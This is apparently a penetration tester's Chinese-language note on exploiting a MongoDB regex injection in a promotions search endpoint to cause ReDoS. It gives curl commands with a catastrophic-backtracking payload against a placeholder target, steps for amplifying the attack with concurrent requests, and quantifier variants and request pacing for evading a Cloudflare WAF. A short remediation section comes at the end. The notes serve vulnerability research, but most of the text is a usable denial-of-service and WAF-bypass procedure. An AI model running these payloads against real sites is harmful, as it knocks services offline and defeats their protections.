# 识别与利用流程

## 1) 确认正则通路（4 个对照）
```
GET /get-promotions?origin=WEB&search=.*&activeFilter=all&page=1&limit=12   -> 200 total=全量
GET ...&search=(                                   -> 500 {"status":"ERROR","message":"Something went wrong"}
GET ...&search=Relax  /  search=relax              -> total 相同 => 大小写不敏感
GET ...&search[$regex]=.*                          -> total=0 => 仅字符串入 $regex，非对象注入
```
再判断匹配字段面：挑一个只出现在正文/text 的词（如 novembarsko）→ total>0 说明 title+text 都参与匹配。

## 2) ReDoS 放大（按“服务器端执行”选型，别指望 JS 侧一定会卡死）
在 Windows/Linux 本地先小步试，--max-time 控制上限，间隔 8-10s 避免 WAF：
```bash
UA='Mozilla/5.0 ... Chrome/124.0 Safari/537.36'
# 灾难性回溯模式（对不含 z 的标题/正文全量扫描）
curl -s -k --max-time 60 -H "User-Agent: $UA" \
 'https://TARGET/get-promotions?origin=WEB&search=%28.%2Aa%29%7B25%7Dz&activeFilter=all&page=1&limit=12' \
 -w 'HTTP=%{http_code} size=%{size_download} time=%{time_total}\n'
```
- 命中：HTTP 504（网关等上游超时）/ time_total 40s+；或客户端先超时无字节。
- 对照组（必须做，防误报）：`^(\w+)+zzzz$`、`^(\S+\s?)+!$` 一般 200/1-2s。
- 并发放大验证（≤3-5 条，限时 60s）：多条同 payload 全部同样超时，同时探测正常接口/正常 search 是否正常。
  - 正常请求不受影响 => 阻塞在 DB 查询（Mongo PCRE 回溯），按查询占用 worker/连接，可叠加；
  - 正常请求也挂 => Node 事件循环被 JS 正则阻塞，整站受影响，危害更高。

## 3) WAF 变体（Cloudflare 常见）
- `{20}` 量词可能被 WAF 403 拦截，`{25}` 有时放行；多做 2-3 个量词/分组变体：`(.*a){24}z`、`(.+a){25}z`、`([\s\S]*a){25}z`。
- 直接公网（经 CDN）能挂起就无需源站 IP；CDN 若 524/504 说明已打到源站。

## 4) 坑
- limit 常被服务端钳制（本例 10000→12），不要用 limit 判断注入。
- 不要用 `$where`/对象参数判断：Express qs 里 `search[$regex]` 通常被当成对象/字符串，不等价。
- 504 是网关超时，不代表注入无效；要看单请求耗时与对照。
- 别把公开数据“拉全量”当成果；价值在 ReDoS/资源耗尽是否成立、是否公网可达、WAF 是否覆盖。

## 修复
转义用户输入（escape-string-regexp / preg_quote）或改 $text 索引；限长 ≤64、禁嵌套量词；查询 maxTimeMS≈2000；网关限速 + WAF 补量词规则。